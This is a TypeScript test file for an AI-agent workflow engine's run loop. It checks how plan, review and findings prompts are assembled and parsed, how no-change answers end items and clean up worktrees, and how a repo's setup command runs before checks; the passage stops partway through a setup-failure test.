import { appendFileSync, existsSync, mkdirSync, readFileSync, statSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import type { AgentRuntime } from "../../kernel/ports/index.js";
import { type ItemId, parseWorkflowRecord, type WorkflowRecord } from "../../kernel/schemas/index.js";
import type { Agent } from "../config/index.js";
import { ItemStore, openDecisions } from "../items/index.js";
import { EVIDENCE_MARKS_RULE, FINDINGS_RULE, FLAGS_RULE, HEADLINE_RULE, MUST_RULE, PLAN_RULE, REVIEWER_HEADLINE_RULE } from "./headline.js";
import { itemRisk } from "./item-risk.js";
import type { RunLoop } from "./index.js";
import { mayHandOverCheckOutput } from "./run-loop.js";
import * as RULES from "./testing/rules-text.js";
import { AGENTS, answer, BUILD_CHECKED, clock, engine, FIXED, HOST, item, log, openDecision, plain, QUIET_CHECKED, repo, root, setRepo, setStore, SLOW, start, type StepInput, story, tokamaHome, useRunLoopFixture, workflow, worktreeDir } from "./testing/run-loop-fixture.js";
import { VERDICT_RULE } from "./verdict.js";
import { after, type Behavior, edits, fakeRuntime, says } from "./testing/fake-runtime.js";

// Run loop: the plan, review and findings blocks, and the repo's setup command.
useRunLoopFixture();

describe("run loop: a step you approve says no change is needed", () => {
  const PLAN_BUILD = () => workflow([{ id: "plan", doneWhen: "you approve", maxAttempts: 3 }, { id: "build" }]);
  const ANSWER = "The answer.\nHEADLINE: About half a day of work.\nPOINT: 4 files would change\nNO_CHANGE: yes";
  const mainTip = () => plain(repo.path, "rev-parse", "main");
  /** The loop that holds the item is the one that answers it. */
  let current: RunLoop;
  const started = async (runtime: AgentRuntime, tpl = PLAN_BUILD()): Promise<ItemId> => {
    current = engine(runtime);
    return start(current, tpl);
  };

  // Tests that only read the prompts the agent was sent share one run per workflow shape: the first
  // of them makes the run, the others read the same calls. The repo's whole config, but not its
  // path (a fresh folder per test), is part of the shape.
  const runs = new Map<string, Promise<unknown>>();
  const shared = <T>(shape: string, run: () => Promise<T>): Promise<T> => {
    const key = `${shape}|${JSON.stringify({ ...repo, path: undefined })}`;
    if (!runs.has(key)) runs.set(key, run());
    return runs.get(key) as Promise<T>;
  };
  const sharedRun = (shape: string, tpl: () => WorkflowRecord, script: readonly Behavior[]) =>
    shared(shape, async () => {
      const runtime = fakeRuntime(script);
      await start(engine(runtime), tpl());
      return runtime;
    });
  /** The prompts of a step you approve with a step after it, of one with none, and of the steps around one. */
  const planFirst = () => sharedRun("plan then build", PLAN_BUILD, [says(ANSWER)]);
  const planLast = () => sharedRun("plan only", () => workflow([{ id: "plan", doneWhen: "you approve" }]), [says(ANSWER)]);
  const planSecond = () => sharedRun("build then plan", () => workflow([{ id: "build" }, { id: "plan", doneWhen: "you approve" }]), [edits(FIXED)]);
  const reviewSecond = () =>
    sharedRun("build then review", () => workflow([{ id: "build" }, { id: "review", agentId: "reviewer", doneWhen: "reviewer approves", ifChangesRequested: { action: "ask" } }]), [says("Fine.\nHEADLINE: ok\nVERDICT: approve")]);

  it("only a step you approve with a step after it is asked for the line", SLOW, async () => {
    expect((await planFirst()).calls[0]?.request.prompt).toContain("NO_CHANGE: yes");
    expect((await planLast()).calls[0]?.request.prompt).not.toContain("NO_CHANGE");
    expect((await planSecond()).calls[0]?.request.prompt).not.toContain("NO_CHANGE");
    expect((await reviewSecond()).calls.every((call) => !call.request.prompt.includes("NO_CHANGE"))).toBe(true);
  });

  it("with the line and no changed file, the card proposes finishing: no Approve, the attempt records it", SLOW, async () => {
    const id = await started(fakeRuntime([says(ANSWER)]));
    const asked = openDecision(id)!;
    expect(asked).toMatchObject({ kind: "plan_approval", stepId: "plan", proposes: "no_change", change: { files: 0 } });
    expect(asked.choices.map((c) => c.id)).toEqual(["no_action_needed", "request_changes", "stop"]);
    expect(item(id).steps[0]?.attempts[0]?.said).toMatchObject({ headline: "About half a day of work.", points: ["4 files would change"], noChange: true, readMinutes: 1 });
    expect(item(id).state).toBe("needs_you");
  });

  it("Finish ends the item with its answer and removes the worktree it did not need", SLOW, async () => {
    const before = await mainTip();
    const id = await started(fakeRuntime([says(ANSWER)]));
    await answer(current, id, "no_action_needed");
    const ended = item(id);
    expect(ended).toMatchObject({ state: "done", outcome: { kind: "no_action_needed", detail: "No change needed: the answer is the result." } });
    expect(ended.outcome?.commits).toBeUndefined();
    expect(story(id).slice(-3)).toEqual(["item_ended no_action_needed", "finish_started", "discarded"]);
    expect(ended.finish?.worktreeRemoved).toBe(true);
    expect(existsSync(worktreeDir(id))).toBe(false);
    expect(await plain(repo.path, "branch", "--list", ended.worktrees[0]!.branch)).toBe("");
    expect(await mainTip()).toBe(before);
  });

  it("keeps the worktree when files appeared in it while the card waited", SLOW, async () => {
    const id = await started(fakeRuntime([says(ANSWER)]));
    writeFileSync(join(worktreeDir(id), "notes.txt"), "mine\n");
    await answer(current, id, "no_action_needed");
    expect(item(id).outcome?.kind).toBe("no_action_needed");
    expect(item(id).finish).toBeUndefined();
    expect(existsSync(join(worktreeDir(id), "notes.txt"))).toBe(true);
    expect(story(id)).not.toContain("finish_started");
    // There is no commit to merge or push, whatever the outcome.
    expect(await current.finishItem(id, "merge")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
  });

  it("ignores the line when the step changed a file: the usual question comes", SLOW, async () => {
    const id = await started(fakeRuntime([edits(FIXED, ANSWER)]));
    const asked = openDecision(id)!;
    expect(asked.proposes).toBeUndefined();
    expect(asked.choices.map((c) => c.id)).toEqual(["approve", "request_changes", "no_action_needed", "stop"]);
    expect(item(id).steps[0]?.attempts[0]?.said).not.toHaveProperty("noChange");
  });

  it("ignores a line that is not an exact yes, sits above the headline, or comes with no headline", SLOW, async () => {
    for (const reply of ["Text.\nHEADLINE: A.\nNO_CHANGE: no", "Text.\nHEADLINE: A.\nNO_CHANGE: yes, but build it", "NO_CHANGE: yes\nHEADLINE: A.", "Just text.\nNO_CHANGE: yes"]) {
      const id = await started(fakeRuntime([says(reply)]));
      expect(openDecision(id)?.proposes, reply).toBeUndefined();
    }
  });

  it("reads the line in any letter case and inside list or bold marks", SLOW, async () => {
    const id = await started(fakeRuntime([says("Text.\nHEADLINE: A.\n- **no_change**: YES")]));
    expect(openDecision(id)?.proposes).toBe("no_change");
  });

  it("Build anyway needs a note, runs the step again without the rule, and then asks the usual question", SLOW, async () => {
    const runtime = fakeRuntime([says(ANSWER)]);
    const id = await started(runtime);
    const first = openDecision(id)!;
    expect(await current.resolveDecision(id, first.id, "request_changes")).toMatchObject({ ok: false, error: { code: "invalid_request", message: expect.stringContaining("needs a note") } });
    expect(await current.resolveDecision(id, first.id, "request_changes", "   ")).toMatchObject({ ok: false, error: { code: "invalid_request" } });
    expect(openDecision(id)?.id).toBe(first.id);

    const resolved = await current.resolveDecision(id, first.id, "request_changes", "Yes, add it. CSV only.");
    if (!resolved.ok) throw new Error(resolved.error.message);
    await current.settled(id);
    expect(runtime.calls).toHaveLength(2);
    expect(runtime.calls[1]?.request.prompt).toContain("You asked for changes:\nYes, add it. CSV only.");
    expect(runtime.calls[1]?.request.prompt).not.toContain("NO_CHANGE");
    // The agent says the line again; it was not asked for, so the usual question comes.
    const again = openDecision(id)!;
    expect(again).toMatchObject({ kind: "plan_approval", stepId: "plan" });
    expect(again.proposes).toBeUndefined();
    expect(again.choices.map((c) => c.id)).toEqual(["approve", "request_changes", "no_action_needed", "stop"]);
    expect(item(id).steps[0]?.attempts[1]?.said).not.toHaveProperty("noChange");
    // A normal change request on the new plan does not bring the rule back.
    await answer(current, id, "request_changes", "plan_approval");
    expect(runtime.calls[2]?.request.prompt).not.toContain("NO_CHANGE");
  });

  describe("the plan block", () => {
    const PLAN = [
      "The plan.",
      "HEADLINE: Add a CSV export.",
      "CHOICE: Format | CSV only | no Excel",
      "REACH: files | src/export.ts (new)",
      "REACH: deps | none",
      "REACH: services | none",
      "REACH: secrets | none",
      "RISK: Large exports are slow.",
    ].join("\n");
    const lines = (messages: string[]) => ({ log: (message: string) => messages.push(message) });

    it("only a step you approve with a step after it is asked for it; every other prompt is as before", SLOW, async () => {
      const plan = await planFirst();
      expect(plan.calls[0]?.request.prompt).toContain("CHOICE: <what was open>");
      expect(plan.calls[0]?.request.prompt).toContain("REACH: services |");
      // The rules come in the order headline, plan, no change.
      const prompt = plan.calls[0]!.request.prompt;
      expect(prompt.indexOf("HEADLINE: <one line")).toBeLessThan(prompt.indexOf("CHOICE: <what was open>"));
      expect(prompt.indexOf("CHOICE: <what was open>")).toBeLessThan(prompt.indexOf("NO_CHANGE: yes"));

      const last = await planLast();
      const first = await planSecond();
      const reviewed = await reviewSecond();
      for (const runtime of [last, first, reviewed]) expect(runtime.calls.every((call) => !call.request.prompt.includes("CHOICE:") && !call.request.prompt.includes(PLAN_RULE))).toBe(true);
      // The last step's prompt ends with the headline rule alone, as before.
      expect(last.calls[0]?.request.prompt).toContain(HEADLINE_RULE);
    });

    it("keeps the rule after Build anyway, and drops only the no-change line", SLOW, async () => {
      const runtime = fakeRuntime([says("The answer.\nHEADLINE: Half a day.\nNO_CHANGE: yes"), says(PLAN)]);
      const id = await started(runtime);
      expect(openDecision(id)?.proposes).toBe("no_change");
      const resolved = await current.resolveDecision(id, openDecision(id)!.id, "request_changes", "Build it anyway.");
      if (!resolved.ok) throw new Error(resolved.error.message);
      await current.settled(id);
      expect(runtime.calls[0]?.request.prompt).toContain("NO_CHANGE: yes");
      expect(runtime.calls[1]?.request.prompt).toContain("CHOICE: <what was open>");
      expect(runtime.calls[1]?.request.prompt).not.toContain("NO_CHANGE");
    });

    it("stores the plan the agent wrote on the attempt of a step that changed nothing", SLOW, async () => {
      const messages: string[] = [];
      current = engine(fakeRuntime([says(PLAN)]), lines(messages));
      const id = await start(current, PLAN_BUILD());
      expect(item(id).steps[0]?.attempts[0]?.said?.plan).toEqual({
        choices: [{ open: "Format", picked: "CSV only", means: "no Excel" }],
        moreChoices: 0,
        reach: [{ kind: "files", value: "src/export.ts (new)" }, { kind: "deps", none: true }, { kind: "services", none: true }, { kind: "secrets", none: true }],
        risks: ["Large exports are slow."],
        moreRisks: 0,
      });
      expect(messages).toEqual([expect.stringContaining("plan block of step plan: full")]);
    });

    it("stores an empty plan when the agent left the lines out, and logs it", SLOW, async () => {
      const messages: string[] = [];
      current = engine(fakeRuntime([says("A plan.\nHEADLINE: Do it.")]), lines(messages));
      const id = await start(current, PLAN_BUILD());
      expect(item(id).steps[0]?.attempts[0]?.said?.plan).toEqual({ choices: [], moreChoices: 0, reach: [], risks: [], moreRisks: 0 });
      expect(messages).toEqual([expect.stringContaining("plan block of step plan: headline_only")]);
      const none: string[] = [];
      current = engine(fakeRuntime([says("First line.\nSecond.")]), lines(none));
      await start(current, PLAN_BUILD());
      expect(none).toEqual([expect.stringContaining("plan block of step plan: missing")]);
    });

    it("stores no plan when the step changed a file, and says nothing in the log", SLOW, async () => {
      const messages: string[] = [];
      current = engine(fakeRuntime([edits(FIXED, PLAN)]), lines(messages));
      const id = await start(current, PLAN_BUILD());
      expect(item(id).steps[0]?.attempts[0]?.said).not.toHaveProperty("plan");
      expect(messages).toEqual([]);
    });

    it("sends the note of Request changes to the next attempt word for word", SLOW, async () => {
      const runtime = fakeRuntime([says(PLAN), says(PLAN)]);
      const id = await started(runtime);
      const note = ['Plan again with these changes. Keep the first part of every CHOICE line exactly as written below.', "Change:", '- Format: you picked "CSV only". Instead: CSV and JSON', "Also: keep it small"].join("\n");
      const resolved = await current.resolveDecision(id, openDecision(id)!.id, "request_changes", note);
      if (!resolved.ok) throw new Error(resolved.error.message);
      await current.settled(id);
      expect(runtime.calls[1]?.request.prompt).toContain(`You asked for changes:\n${note}`);
      expect(item(id).steps[0]?.attempts[1]?.said?.plan?.choices).toHaveLength(1);
    });

    it.each([
      ["over 64 KB", 1900],
      ["over 256 KB", 8000],
    ])("a reply %s still lets Request changes start the agent: the block holds its first part and says it was cut", SLOW, async (_label, lines) => {
      const big = `START-OF-REPLY\n${"A long report line with words in it.\n".repeat(lines)}HEADLINE: A long report.`;
      const runtime = fakeRuntime([says(big), says("Short.\nHEADLINE: short")]);
      const id = await started(runtime);
      const resolved = await current.resolveDecision(id, openDecision(id)!.id, "request_changes", "Shorter please.");
      if (!resolved.ok) throw new Error(resolved.error.message);
      await current.settled(id);
      expect(runtime.calls).toHaveLength(2);
      expect(item(id).steps[0]?.attempts.map((attempt) => attempt.result)).toEqual(["passed", "passed"]);
      const prompt = runtime.calls[1]!.request.prompt;
      expect(prompt).toContain("You asked for changes:\nShorter please.");
      expect(prompt).toContain("START-OF-REPLY");
      expect(prompt).toMatch(/cut to the first \d+ of \d+ bytes/);
      expect(prompt).not.toContain("HEADLINE: A long report.");
    });

    it("a re-plan after Request changes sees the plan the engineer commented on, and the first plan does not", SLOW, async () => {
      const runtime = fakeRuntime([says(PLAN), says(PLAN)]);
      const id = await started(runtime);
      const resolved = await current.resolveDecision(id, openDecision(id)!.id, "request_changes", "Add JSON too.");
      if (!resolved.ok) throw new Error(resolved.error.message);
      await current.settled(id);
      expect(runtime.calls[0]?.request.prompt).not.toContain("your previous reply");
      const second = runtime.calls[1]!.request.prompt;
      expect(second).toContain("your previous reply, the version the engineer read");
      expect(second).toContain("CHOICE: Format | CSV only | no Excel");
      // The headline block is the card's, not the reply the engineer read.
      expect(second).not.toContain("HEADLINE: Add a CSV export.");
      expect(second.indexOf("your previous reply")).toBeLessThan(second.indexOf("You asked for changes:\nAdd JSON too."));
    });
  });

  describe("the review and findings blocks", () => {
    const REVIEWED = [
      "The fetch leaks a timer.",
      "HEADLINE: Needs work.",
      "MUST: src/weather.js:41 | the 5 s timeout is never cleared",
      "MUST: test/weather.test.js | no test for the fallback",
      "VERDICT: changes",
    ].join("\n");
    const FOUND = ["Write-up.", "HEADLINE: A filter drops refunded orders.", "EVIDENCE: src/export/query.ts:88 | the filter, added in commit 4f1c2aa", "NEXT: Remove the filter."].join("\n");
    const lines = (messages: string[]) => ({ log: (message: string) => messages.push(message) });
    const REVIEW_WORKFLOW = () =>
      workflow([
        { id: "build" },
        { id: "review", agentId: "reviewer", doneWhen: "reviewer approves", ifChangesRequested: { action: "ask" } },
      ]);
    const FINDINGS_WORKFLOW = (steps: readonly StepInput[] = [{ id: "investigate" }], finish = ["findings"]) =>
      workflow(steps, { finish, uses: { repos: { picked: "read", named: [] }, connections: [] } });
    const withReviewer = (builder: AgentRuntime, reviewer: AgentRuntime, messages: string[] = []) => engine(builder, { runtime: (a) => (a.id === "reviewer" ? reviewer : builder), ...lines(messages) });

    // The prompts of a builder and its reviewer, and of the two steps of a findings workflow, are read by more than one test.
    const reviewRun = () =>
      shared("build then reviewer", async () => {
        const builder = fakeRuntime([edits(FIXED)]);
        const reviewer = fakeRuntime([says("Fine.\nHEADLINE: ok\nVERDICT: approve")]);
        await start(withReviewer(builder, reviewer), REVIEW_WORKFLOW());
        return { builder, reviewer };
      });
    const findingsTwoSteps = () => sharedRun("findings in two steps", () => FINDINGS_WORKFLOW([{ id: "look" }, { id: "answer" }]), [says("Looked.\nHEADLINE: x"), says(FOUND)]);

    it("a reviewer is asked for MUST lines above the verdict line, and no other step is", SLOW, async () => {
      setRepo({ ...repo, checks: [] });
      const { builder, reviewer } = await reviewRun();
      const prompt = reviewer.calls[0]!.request.prompt;
      expect(prompt).toContain(REVIEWER_HEADLINE_RULE + MUST_RULE + FLAGS_RULE + VERDICT_RULE);
      expect(prompt.indexOf("MUST: <where")).toBeLessThan(prompt.indexOf("VERDICT: approve"));
      expect(builder.calls[0]!.request.prompt).not.toMatch(/MUST:|EVIDENCE:|NEXT:/);
    });

    it("the last step of a findings workflow gets EVIDENCE and NEXT after the headline rule; a document finish and earlier steps get no EVIDENCE or NEXT line", SLOW, async () => {
      const last = fakeRuntime([says(FOUND)]);
      await start(engine(last), FINDINGS_WORKFLOW());
      expect(last.calls[0]!.request.prompt).toContain(HEADLINE_RULE + FINDINGS_RULE);
      expect(last.calls[0]!.request.prompt).toContain("EVIDENCE: <one of the four starts below> <where");

      const two = await findingsTwoSteps();
      expect(two.calls[0]!.request.prompt).not.toMatch(/EVIDENCE:|NEXT:/);
      expect(two.calls[1]!.request.prompt).toContain(FINDINGS_RULE);

      const document = fakeRuntime([says("Doc.\nHEADLINE: x")]);
      await start(engine(document), FINDINGS_WORKFLOW([{ id: "write" }], ["document"]));
      expect(document.calls[0]!.request.prompt).toMatch(/HEADLINE: <one line[^]*$/);
      expect(document.calls[0]!.request.prompt).not.toMatch(/EVIDENCE:|NEXT:/);
      expect(document.calls[0]!.request.prompt).toContain(HEADLINE_RULE);
      expect(document.calls[0]!.request.prompt).not.toContain(FINDINGS_RULE);
      expect(document.calls[0]!.request.prompt).not.toContain(EVIDENCE_MARKS_RULE);
    });

    // A user-written workflow (no built-in) with no word about marks in its text: the marks come from Tokama.
    it("every agent step of a findings workflow is told the four marks: the last with FINDINGS_RULE, earlier ones with EVIDENCE_MARKS_RULE; a reviewer step and a commit workflow get neither", SLOW, async () => {
      const two = await findingsTwoSteps();
      expect(two.calls[0]!.request.prompt).toContain(HEADLINE_RULE + EVIDENCE_MARKS_RULE);
      expect(two.calls[0]!.request.prompt).not.toContain(FINDINGS_RULE);
      expect(two.calls[1]!.request.prompt).toContain(HEADLINE_RULE + FINDINGS_RULE);
      expect(two.calls[1]!.request.prompt).not.toContain(EVIDENCE_MARKS_RULE);
      for (const call of two.calls) for (const start of ['"checked:"', '"checked again:"', '"from earlier notes:"', '"not checked:"']) expect(call.request.prompt).toContain(start);

      const builder = fakeRuntime([says("Looked.\nHEADLINE: x")]);
      const reviewer = fakeRuntime([says(`Fine.\nHEADLINE: ok\nVERDICT: approve`)]);
      const reviewed = FINDINGS_WORKFLOW([{ id: "look" }, { id: "review", agentId: "reviewer", doneWhen: "reviewer approves", ifChangesRequested: { action: "ask" } }]);
      await start(withReviewer(builder, reviewer), reviewed);
      expect(builder.calls[0]!.request.prompt).toContain(EVIDENCE_MARKS_RULE);
      expect(reviewer.calls[0]!.request.prompt).not.toContain(EVIDENCE_MARKS_RULE);
      expect(reviewer.calls[0]!.request.prompt).not.toContain('"not checked:"');

      const commit = fakeRuntime([edits(FIXED)]);
      await start(engine(commit), workflow([{ id: "build" }]));
      expect(commit.calls[0]!.request.prompt).not.toContain('"not checked:"');
    });

    // The guard: what each kind of step is told, against the literal text of rules.ts, and nothing else after the step's own words.
    it("every kind of step gets exactly the rules it got before, as the literal text", SLOW, async () => {
      setRepo({ ...repo, checks: [] });
      const after = (runtime: ReturnType<typeof fakeRuntime>, call: number, id: string) => {
        const prompt = runtime.calls[call]!.request.prompt;
        const at = prompt.indexOf(`Do the ${id} step.`);
        expect(at, `the instructions of ${id}`).toBeGreaterThan(-1);
        return prompt.slice(at + `Do the ${id} step.`.length);
      };
      const startsWith = (text: string, rules: string) => expect(text.slice(0, rules.length)).toBe(rules);

      // Fix and Change: a step that only works gets the headline rule.
      const fix = fakeRuntime([edits(FIXED)]);
      await start(engine(fix), workflow([{ id: "build" }]));
      startsWith(after(fix, 0, "build"), RULES.HEADLINE + RULES.ASK);
      for (const rule of [RULES.PLAN, RULES.MUST, RULES.FINDINGS, RULES.NO_CHANGE]) expect(after(fix, 0, "build")).not.toContain(rule);

      // Plan: headline, plan, no change, then the question rule every step but a reviewer's gets. Build of Plan and build: the headline rule and the question rule.
      const plan = fakeRuntime([says("A plan.\nHEADLINE: x")]);
      await start(engine(plan), PLAN_BUILD());
      startsWith(after(plan, 0, "plan"), RULES.HEADLINE + RULES.PLAN + RULES.NO_CHANGE + RULES.ASK);
      const built = fakeRuntime([says("A plan.\nHEADLINE: x"), edits(FIXED)]);
      const id = await started(built);
      await answer(current, id, "approve");
      startsWith(after(built, 1, "build"), RULES.HEADLINE + RULES.ASK);

      // Plan after Build anyway: the plan rule stays, the no-change line goes.
      const again = fakeRuntime([says("The answer.\nHEADLINE: Half a day.\nNO_CHANGE: yes"), says("The plan.\nHEADLINE: Add it.")]);
      const asked = await started(again);
      const resolved = await current.resolveDecision(asked, openDecision(asked)!.id, "request_changes", "Build it anyway.");
      if (!resolved.ok) throw new Error(resolved.error.message);
      await current.settled(asked);
      // The note it was sent with is a note on the item: this fixture's plan step has an agent that may edit, so it is asked for the NOTE line too, before the question rule.
      startsWith(after(again, 1, "plan"), RULES.HEADLINE + RULES.PLAN + RULES.NOTES + RULES.PLAN_NOTES + RULES.ASK);
      expect(after(again, 1, "plan")).not.toContain(RULES.NO_CHANGE);

      // The last step of a document finish: the headline rule and the question rule. A findings workflow's last step: headline, findings, question.
      const document = fakeRuntime([says("Doc.\nHEADLINE: x")]);
      await start(engine(document), FINDINGS_WORKFLOW([{ id: "write" }], ["document"]));
      startsWith(after(document, 0, "write"), RULES.HEADLINE + RULES.ASK);
      expect(after(document, 0, "write")).not.toContain("EVIDENCE:");
      const findings = fakeRuntime([says(FOUND)]);
      await start(engine(findings), FINDINGS_WORKFLOW());
      startsWith(after(findings, 0, "investigate"), RULES.HEADLINE + RULES.FINDINGS + RULES.ASK);
      // An earlier step of a findings workflow: headline, the marks, question.
      const early = fakeRuntime([says("Looked.\nHEADLINE: x"), says(FOUND)]);
      await start(engine(early), FINDINGS_WORKFLOW([{ id: "look" }, { id: "answer" }]));
      startsWith(after(early, 0, "look"), RULES.HEADLINE + RULES.EVIDENCE_MARKS + RULES.ASK);

      // Plan and build's Review: the reviewer's headline rule, the must-fix rule, the verdict rule last.
      const { reviewer } = await reviewRun();
      startsWith(after(reviewer, 0, "review"), RULES.REVIEWER_HEADLINE + RULES.MUST + RULES.FLAGS + RULES.VERDICT);
    });

    it("stores the MUST lines of a review that asks for changes, and logs the count", SLOW, async () => {
      setRepo({ ...repo, checks: [] });
      const messages: string[] = [];
      const id = await start(withReviewer(fakeRuntime([edits(FIXED)]), fakeRuntime([says(REVIEWED)]), messages), REVIEW_WORKFLOW());
      const attempt = item(id).steps.find((s) => s.id === "review")?.attempts[0];
      expect(attempt?.said?.review).toEqual({
        mustFix: [
          { where: "src/weather.js:41", what: "the 5 s timeout is never cleared" },
          { where: "test/weather.test.js", what: "no test for the fallback" },
        ],
        moreMustFix: 0,
      });
      expect(messages).toEqual([expect.stringContaining("review block of step review: 2 must-fix, verdict changes")]);
    });

    it("a MUST line below the VERDICT line is no run failure", SLOW, async () => {
      setRepo({ ...repo, checks: [] });
      const id = await start(withReviewer(fakeRuntime([edits(FIXED)]), fakeRuntime([says("Notes.\nHEADLINE: Needs work.\nVERDICT: changes\nMUST: a.ts:3 | leak")])), REVIEW_WORKFLOW());
      expect(story(id)).toContain("attempt_ended review#1 failed");
      expect(story(id).join("\n")).not.toContain("run_failed");
      expect(item(id).steps.find((s) => s.id === "review")?.attempts[0]?.said?.review?.mustFix).toEqual([{ where: "a.ts:3", what: "leak" }]);
    });

    it("an approve with MUST lines passes, stores the lines and logs both", SLOW, async () => {
      setRepo({ ...repo, checks: [] });
      const messages: string[] = [];
      const id = await start(withReviewer(fakeRuntime([edits(FIXED)]), fakeRuntime([says("Fine.\nHEADLINE: Ready.\nMUST: a.ts | a nit\nVERDICT: approve")]), messages), REVIEW_WORKFLOW());
      expect(story(id)).toContain("attempt_ended review#1 passed");
      expect(item(id).steps.find((s) => s.id === "review")?.attempts[0]?.said?.review?.mustFix).toEqual([{ where: "a.ts", what: "a nit" }]);
      expect(messages).toEqual([expect.stringContaining("review block of step review: 1 must-fix, verdict approve")]);
    });

    it("a review that asks for changes without MUST lines stores an empty record", SLOW, async () => {
      setRepo({ ...repo, checks: [] });
      const messages: string[] = [];
      const id = await start(withReviewer(fakeRuntime([edits(FIXED)]), fakeRuntime([says("Add a test.\nHEADLINE: Needs a test.\nVERDICT: changes")]), messages), REVIEW_WORKFLOW());
      expect(item(id).steps.find((s) => s.id === "review")?.attempts[0]?.said?.review).toEqual({ mustFix: [], moreMustFix: 0 });
      expect(messages).toEqual([expect.stringContaining("0 must-fix, verdict changes")]);
    });

    it("a step before the reviewer stores no review record", SLOW, async () => {
      const id = await start(withReviewer(fakeRuntime([edits(FIXED)]), fakeRuntime([says(REVIEWED)])), REVIEW_WORKFLOW());
      expect(item(id).steps.find((s) => s.id === "build")?.attempts[0]?.said ?? {}).not.toHaveProperty("review");
    });

    it("stores the evidence and next step the last step of a findings workflow wrote, and logs the coverage", SLOW, async () => {
      const messages: string[] = [];
      const id = await start(engine(fakeRuntime([says(FOUND)]), lines(messages)), FINDINGS_WORKFLOW());
      expect(item(id).steps[0]?.attempts[0]?.said?.findings).toEqual({ evidence: [{ where: "src/export/query.ts:88", what: "the filter, added in commit 4f1c2aa" }], moreEvidence: 0, next: "Remove the filter." });
      expect(messages).toEqual(["item " + id + ": findings block of step investigate: full, evidence lines without a mark: 1"]);
    });

    it("stores an empty findings record when the agent wrote no lines, and logs it", SLOW, async () => {
      const messages: string[] = [];
      const id = await start(engine(fakeRuntime([says("Write-up.\nHEADLINE: Answer.")]), lines(messages)), FINDINGS_WORKFLOW());
      expect(item(id).steps[0]?.attempts[0]?.said?.findings).toEqual({ evidence: [], moreEvidence: 0 });
      expect(messages).toEqual([expect.stringContaining("findings block of step investigate: headline_only")]);
      const none: string[] = [];
      await start(engine(fakeRuntime([says("First line.\nSecond.")]), lines(none)), FINDINGS_WORKFLOW());
      expect(none).toEqual([expect.stringContaining("findings block of step investigate: missing")]);
    });

    it("logs the findings coverage whatever ends the step, and stores the record", SLOW, async () => {
      const messages: string[] = [];
      current = engine(fakeRuntime([says(FOUND)]), lines(messages));
      const id = await start(current, FINDINGS_WORKFLOW([{ id: "investigate", doneWhen: "you approve" }]));
      expect(messages).toEqual([expect.stringContaining("findings block of step investigate: full")]);
      expect(item(id).steps[0]?.attempts[0]?.said?.findings?.next).toBe("Remove the filter.");
    });

    it("a step of a document finish stores neither record", SLOW, async () => {
      const id = await start(engine(fakeRuntime([says(FOUND)])), FINDINGS_WORKFLOW([{ id: "write" }], ["document"]));
      expect(item(id).steps[0]?.attempts[0]?.said).not.toHaveProperty("findings");
      expect(item(id).steps[0]?.attempts[0]?.said).not.toHaveProperty("review");
    });
  });

  it("the quiet End: no action needed of an ordinary plan question ends as before and keeps its worktree", SLOW, async () => {
    const id = await started(fakeRuntime([edits(FIXED)]));
    await answer(current, id, "no_action_needed");
    expect(item(id).outcome).toMatchObject({ kind: "no_action_needed", detail: "Ended: no action needed." });
    expect(item(id).finish).toBeUndefined();
    expect(existsSync(worktreeDir(id))).toBe(true);
    // Its worktree holds changes: the discard command refuses it.
    expect(await current.finishItem(id, "discard")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
    expect(existsSync(worktreeDir(id))).toBe(true);
  });
});

describe("the repo's setup command", () => {
  /** A setup script in the repo that counts its runs outside the worktree and fails on the runs named. */
  async function countingSetup(failOn: readonly number[], message = "lockfile is out of date", before = ""): Promise<string> {
    const counter = join(root, "setup-runs");
    writeFileSync(join(repo.path, "count-setup.sh"), `n=$(cat '${counter}' 2>/dev/null || echo 0)\nn=$((n + 1))\necho $n > '${counter}'\nmkdir -p node_modules\ntouch node_modules/installed\n${failOn.map((run) => `[ "$n" = ${run} ] && { ${before}echo '${message}'; exit 1; }`).join("\n")}\nexit 0\n`);
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "setup script");
    setRepo({ ...repo, setup: "sh count-setup.sh" });
    return counter;
  }
  const runsOf = (counter: string) => Number(readFileSync(counter, "utf8").trim());

  it("runs at Start and before each checks run, and stays out of the checks: it is the attempt's setup", SLOW, async () => {
    const counter = await countingSetup([]);
    const id = await start(engine(fakeRuntime([edits(FIXED)])), workflow([BUILD_CHECKED]));
    expect(item(id).state).toBe("done");
    expect(runsOf(counter)).toBe(2);
    const attempt = item(id).steps[0]!.attempts[0]!;
    expect(attempt.setup).toMatchObject({ command: "sh count-setup.sh", passed: true, exitCode: 0, outputFile: "attempts/build-1/setup.log" });
    // Only the real check is a check: counts, risk and repeats never see the setup.
    expect(attempt.checks.map((check) => check.command)).toEqual(["sh check.sh"]);
    expect(story(id).filter((line) => line.startsWith("check "))).toEqual(["check sh count-setup.sh passed", "check sh check.sh passed"]);
  });

  it("is the workflow's own setup when the workflow has one: the workflow replaces the repo's", SLOW, async () => {
    setRepo({ ...repo, setup: "sh does-not-exist.sh" });
    const id = await start(engine(fakeRuntime([edits(FIXED)])), workflow([BUILD_CHECKED], { setup: "sh setup.sh" }));
    expect(item(id).state).toBe("done");
    expect(item(id).steps[0]!.attempts[0]!.setup?.command).toBe("sh setup.sh");
  });

  it("is read as it is now: a fix to the repo's command applies to Run setup again at Start", SLOW, async () => {
    const counter = await countingSetup([1]);
    const loop = engine(fakeRuntime([edits(FIXED)]));
    const id = await start(loop, workflow([BUILD_CHECKED]));
    expect(openDecision(id)).toMatchObject({
      kind: "run_failure",
      setupFailed: { when: "start", command: "sh count-setup.sh", ended: "failed", exitCode: 1, lastLine: "lockfile is out of date", checksNotRun: 0 },
      choices: [{ id: "retry_step", label: "Run setup again" }, { id: "stop" }],
      detail: expect.stringContaining("Setup failed before build started."),
    });
    // No attempt exists yet, and no baseline was taken.
    expect(item(id).steps.every((step) => step.attempts.length === 0)).toBe(true);
    expect(item(id).worktrees[0]?.protectedDigest).toBeUndefined();
    setRepo({ ...repo, setup: "sh setup.sh" });
    await answer(loop, id, "retry_step");
    expect(item(id).state).toBe("done");
    expect(runsOf(counter)).toBe(1);
  });

  it("a failed setup before the checks keeps the attempt open and asks; the checks are not started and count as nothing", SLOW, async () => {
    const counter = await countingSetup([2]);
    const runtime = fakeRuntime([edits(FIXED)]);
    const loop = engine(runtime);
    const id = await start(loop, workflow([BUILD_CHECKED]));
    expect(runtime.calls).toHaveLength(1);
    expect(openDecision(id)).toMatchObject({
      kind: "run_failure",
